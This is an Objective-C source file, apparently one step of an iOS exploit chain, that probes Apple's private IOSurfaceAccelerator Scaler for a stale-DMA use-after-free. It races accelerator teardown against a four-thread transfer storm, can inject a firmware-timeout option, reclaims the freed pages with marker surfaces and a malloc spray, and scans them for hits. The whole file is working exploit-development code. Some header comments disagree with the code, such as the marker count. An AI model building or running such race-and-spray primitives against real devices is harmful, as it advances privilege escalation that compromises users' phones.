// scaler_pgf.m — stale-DMA page-reuse oracle (the BLOCKERS_SOLVED chain, step 3-6 device test).
//
// Premise under test: a Scaler DMA still in flight when its client is torn down
// keeps writing through a stale DART TLB; the freed pages are then reclaimed by
// fresh IOSurface allocations; the stale DMA's output lands in a surface the
// app now owns. Observable: a marker surface whose pixels are not its marker.
//
// Sequence (one binding call):
//   1. src 32x32 striped green/red, dst 128x128; accelerator opened; warm-up
//   2. storm of transfers on 4 threads for `ms` (queue the DMA)
//   3. release accelerator + src/dst (the race: teardown with DMA in flight)
//   4. allocate 64 marker surfaces, each pixel = its 32-bit tag
//   5. wait 3 s for the stale DMA to finish
//   6. scan every marker surface for green/red rows
// Control mode (b27_spgf_run with free=0): same, but nothing is freed —
// markers must all stay clean; any hit there is a bug in the oracle itself.
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <dlfcn.h>
#include <pthread.h>
#include <unistd.h>
#include <mach/mach.h>
#import <Foundation/Foundation.h>
#import <IOSurface/IOSurfaceRef.h>
#import <IOKit/IOReturn.h>
#include "sptm_compat.h"

#define SPGF_LOG_SIZE 8192
#define SPGF_MARKERS  32
#define SPGF_SPRAY    8
#define SPGF_SPRAY_SZ (1u << 20)

static char g_logbuf[SPGF_LOG_SIZE];
static size_t g_logbuf_len = 0;

#define SPGLOG(fmt, ...) do { \
    SPTM_LOG("[SPGF] " fmt, ##__VA_ARGS__); \
    int _n = snprintf(g_logbuf + g_logbuf_len, \
                      SPGF_LOG_SIZE - g_logbuf_len, \
                      "[SPGF] " fmt "\n", ##__VA_ARGS__); \
    if (_n > 0) { \
        size_t _avail = SPGF_LOG_SIZE - 1 - g_logbuf_len; \
        g_logbuf_len += ((size_t)_n < _avail) ? (size_t)_n : _avail; \
    } \
} while (0)

typedef void *IOSurfaceAcceleratorRef;
/* the real signatures (SPTM-main research note):
 *   IOReturn IOSurfaceAcceleratorCreate(CFAllocatorRef, uint64_t flags, IOSurfaceAcceleratorRef *out);
 *   IOReturn IOSurfaceAcceleratorTransferSurface(accel, src, dst, CFDictionaryRef, void *callback);
 */
typedef IOReturn (*SPGCreateFn)(CFAllocatorRef, uint64_t, IOSurfaceAcceleratorRef *);
typedef IOReturn (*SPGTransferFn)(IOSurfaceAcceleratorRef, IOSurfaceRef,
                                  IOSurfaceRef, CFDictionaryRef, void *);

static SPGCreateFn spg_create = NULL;
static SPGTransferFn spg_transfer = NULL;
static int spg_symbols_ok = 0;

static IOSurfaceAcceleratorRef g_accel = NULL;
static IOSurfaceRef g_src = NULL, g_dst = NULL;
static IOSurfaceRef g_markers[SPGF_MARKERS];
static uint8_t *g_spray[SPGF_SPRAY];
static uint8_t g_spray_byte[SPGF_SPRAY];
static volatile int g_storm_running = 0;
static volatile uint64_t g_transfers = 0;
static volatile uint64_t g_transfer_errs = 0;
static uint32_t g_tags[SPGF_MARKERS];
static uint32_t g_hits[SPGF_MARKERS];      /* contaminated pixel count */
static int g_free_in_run = 1;
static int g_fti = 0;                       /* FirmwareTimeoutInject in the transfer options */

static NSDictionary *spg_props(int w, int h, int bpr) {
    return @{
        (id)kIOSurfaceWidth:           @(w),
        (id)kIOSurfaceHeight:          @(h),
        (id)kIOSurfaceBytesPerRow:     @(bpr),
        (id)kIOSurfaceBytesPerElement: @(4),
        (id)kIOSurfacePixelFormat:     @((uint32_t)'BGRA'),
    };
}

static void spg_load_symbols(void) {
    if (spg_symbols_ok) return;
    void *h = dlopen("/System/Library/Frameworks/IOSurface.framework/IOSurface", RTLD_LAZY);
    if (!h) { SPGLOG("dlopen IOSurface failed"); return; }
    spg_create = (SPGCreateFn)dlsym(h, "IOSurfaceAcceleratorCreate");
    spg_transfer = (SPGTransferFn)dlsym(h, "IOSurfaceAcceleratorTransferSurface");
    if (!spg_create || !spg_transfer) {
        SPGLOG("accel symbols missing: create=%p transfer=%p", (void *)spg_create, (void *)spg_transfer);
        return;
    }
    spg_symbols_ok = 1;
}

static IOSurfaceRef spg_make(int w, int h) {
    return IOSurfaceCreate((__bridge CFDictionaryRef)spg_props(w, h, w * 4));
}

static void spg_stripes(IOSurfaceRef s) {
    if (IOSurfaceLock(s, 0x1, 0) != kIOReturnSuccess) return;
    uint32_t *p = (uint32_t *)IOSurfaceGetBaseAddress(s);
    if (p) {
        size_t n = 32 * 32;
        for (size_t i = 0; i < n; i++) {
            size_t y = i / 32;
            p[i] = (y < 16) ? 0xFF00FF00u   /* green */
                            : 0xFFFF0000u;  /* red */
        }
    }
    IOSurfaceUnlock(s, 0, 0);
}

static void spg_marker_fill(IOSurfaceRef s, uint32_t tag) {
    if (IOSurfaceLock(s, 0, 0) != kIOReturnSuccess) return;
    uint32_t *p = (uint32_t *)IOSurfaceGetBaseAddress(s);
    if (p) {
        size_t n = 64 * 64;
        for (size_t i = 0; i < n; i++) p[i] = tag;
    }
    IOSurfaceUnlock(s, 0, 0);
}

static void *storm_thread(void *arg) {
    (void)arg;
    CFDictionaryRef opts = NULL;
    if (g_fti) {
        /* FirmwareTimeoutInject: accepted by the framework (rc=0), consumed by
         * the HW programming path — forces an asynchronous timeout event */
        NSDictionary *o = @{@"FirmwareTimeoutInject": @YES};
        opts = (__bridge CFDictionaryRef)o;
        CFRetain(opts);
    }
    while (g_storm_running) {
        IOSurfaceAcceleratorRef accel = g_accel;
        if (!accel) break;                       /* released under us — exit */
        IOReturn r = spg_transfer(accel, g_src, g_dst, opts, NULL);
        if (r != kIOReturnSuccess) __sync_fetch_and_add(&g_transfer_errs, 1);
        __sync_fetch_and_add(&g_transfers, 1);
        sched_yield();
    }
    if (opts) CFRelease(opts);
    return NULL;
}

const char *b27_spgf_run(double ms_, double free_) {
    g_logbuf_len = 0; g_logbuf[0] = 0;
    SPGLOG("entry: ms=%g free=%g", ms_, free_);
    spg_load_symbols();
    if (!spg_symbols_ok) return "spgf: symbols missing";
    SPGLOG("symbols ok");

    g_free_in_run = (free_ != 0);
    g_transfers = 0; g_transfer_errs = 0;

    /* 1. surfaces + accelerator; dst size falls back until the warm-up passes */
    static const int dst_sizes[] = {512, 384, 256, 128};
    g_src = spg_make(32, 32);
    SPGLOG("src=%p", (void *)g_src);
    if (!g_src) { SPGLOG("surface create failed"); return "spgf: surface failed"; }
    spg_stripes(g_src);
    SPGLOG("stripes written");

    IOSurfaceAcceleratorRef accel = NULL;
    IOReturn cr = spg_create(kCFAllocatorDefault, 0, &accel);
    g_accel = accel;
    SPGLOG("accelerator create: 0x%x accel=%p", cr, g_accel);
    if (cr != kIOReturnSuccess || !g_accel) { SPGLOG("accelerator create failed"); return "spgf: accel failed"; }

    IOReturn r = 0;
    int dst_w = 0, dst_h = 0;
    for (unsigned vi = 0; vi < sizeof dst_sizes / sizeof dst_sizes[0]; vi++) {
        g_dst = spg_make(dst_sizes[vi], dst_sizes[vi]);
        SPGLOG("dst %dx%d = %p", dst_sizes[vi], dst_sizes[vi], (void *)g_dst);
        if (!g_dst) continue;
        dst_w = dst_h = dst_sizes[vi];
        r = spg_transfer(g_accel, g_src, g_dst, NULL, NULL);
        SPGLOG("warm-up transfer @%d: 0x%x", dst_sizes[vi], r);
        if (r == kIOReturnSuccess) break;
        CFRelease(g_dst); g_dst = NULL;
    }
    if (r != kIOReturnSuccess || !g_dst) {
        CFRelease(g_accel); g_accel = NULL;
        CFRelease(g_src); g_src = NULL;
        return "spgf: warm-up failed";
    }
    SPGLOG("dst locked at %dx%d", dst_w, dst_h);

    /* 2. storm — the release happens WHILE the threads are calling */
    if (ms_ < 100) ms_ = 300;
    if (ms_ > 5000) ms_ = 5000;
    g_storm_running = 1;
    pthread_t th[4];
    for (int i = 0; i < 4; i++) {
        pthread_create(&th[i], NULL, storm_thread, NULL);
        pthread_detach(th[i]);              /* a transfer stuck after teardown must not block the run */
    }
    usleep((useconds_t)(ms_ * 1000));
    uint64_t pre_release = g_transfers;
    /* the race: release accelerator + surfaces with threads still in-flight */
    CFRelease(g_accel); g_accel = NULL;
    CFRelease(g_src); g_src = NULL;
    if (g_free_in_run) { CFRelease(g_dst); }
    g_dst = NULL;
    g_storm_running = 0;
    SPGLOG("released at %llu transfers (free=%d) — racing the teardown",
           (unsigned long long)pre_release, g_free_in_run);

    /* 4. reclaim detectors: marker surfaces + a malloc spray */
    memset(g_hits, 0, sizeof g_hits);
    unsigned seed = (unsigned)time(NULL);
    int made = 0;
    for (int i = 0; i < SPGF_MARKERS; i++) {
        g_tags[i] = 0x4d41524b ^ (uint32_t)(seed + i);   /* 'MARK' ^ i */
        g_markers[i] = spg_make(64, 64);
        if (g_markers[i]) { spg_marker_fill(g_markers[i], g_tags[i]); made++; }
    }
    int sprayed = 0;
    for (int i = 0; i < SPGF_SPRAY; i++) {
        g_spray[i] = malloc(SPGF_SPRAY_SZ);
        if (!g_spray[i]) continue;
        g_spray_byte[i] = (uint8_t)(0x30 + i);
        memset(g_spray[i], g_spray_byte[i], SPGF_SPRAY_SZ);
        sprayed++;
        if ((i & 7) == 7) usleep(2000);   /* keep the spray interleaved with the wait */
    }
    SPGLOG("markers: %d created, spray: %d MB", made, sprayed);

    /* 5. wait for the stale DMA */
    usleep(3000000);

    /* 6. scan: marker surfaces and the malloc spray for foreign bytes */
    int contaminated = 0;
    uint32_t first_val = 0;
    for (int i = 0; i < SPGF_MARKERS; i++) {
        if (!g_markers[i]) continue;
        uint32_t v = 0;
        if (IOSurfaceLock(g_markers[i], 0x1, 0) == kIOReturnSuccess) {
            uint32_t *p = (uint32_t *)IOSurfaceGetBaseAddress(g_markers[i]);
            if (p) {
                for (size_t k = 0; k < 64 * 64; k++)
                    if (p[k] != g_tags[i] && p[k] != 0) { g_hits[i]++; if (!v) v = p[k]; }
            }
            IOSurfaceUnlock(g_markers[i], 0, 0);
        }
        if (g_hits[i]) { contaminated++; if (!first_val) first_val = v; }
    }
    int spray_dirty = 0;
    uint32_t spray_val = 0;
    for (int i = 0; i < SPGF_SPRAY; i++) {
        if (!g_spray[i]) continue;
        for (size_t k = 0; k < SPGF_SPRAY_SZ; k++) {
            if (g_spray[i][k] != g_spray_byte[i]) {
                spray_dirty++;
                if (!spray_val) spray_val = 0x1000000u | (uint32_t)g_spray[i][k];
                break;
            }
        }
    }
    for (int i = 0; i < SPGF_MARKERS; i++)
        if (g_markers[i]) CFRelease(g_markers[i]);
    memset(g_markers, 0, sizeof g_markers);
    for (int i = 0; i < SPGF_SPRAY; i++) { free(g_spray[i]); g_spray[i] = NULL; }

    static char result[512];
    snprintf(result, sizeof result,
             "spgf: transfers=%llu errs=%llu markers=%d contaminated=%d first=0x%08x spray_dirty=%d spray=0x%08x%s",
             (unsigned long long)g_transfers, (unsigned long long)g_transfer_errs,
             made, contaminated, first_val, spray_dirty, spray_val,
             (contaminated || spray_dirty) ? "  *** STALE DMA HIT ***" : " (clean)");
    SPGLOG("%s", result);
    return result;
}

void b27_spgf_stop(void) {
    g_storm_running = 0;
}

const char *b27_spgf_log(void) { return g_logbuf; }

void b27_spgf_fti(double on) {
    g_fti = (on != 0) ? 1 : 0;
}

const char *b27_spgf_state(void) {
    static char out[256];
    snprintf(out, sizeof out, "sym=%d fti=%d transfers=%llu errs=%llu",
             spg_symbols_ok, g_fti, (unsigned long long)g_transfers,
             (unsigned long long)g_transfer_errs);
    return out;
}
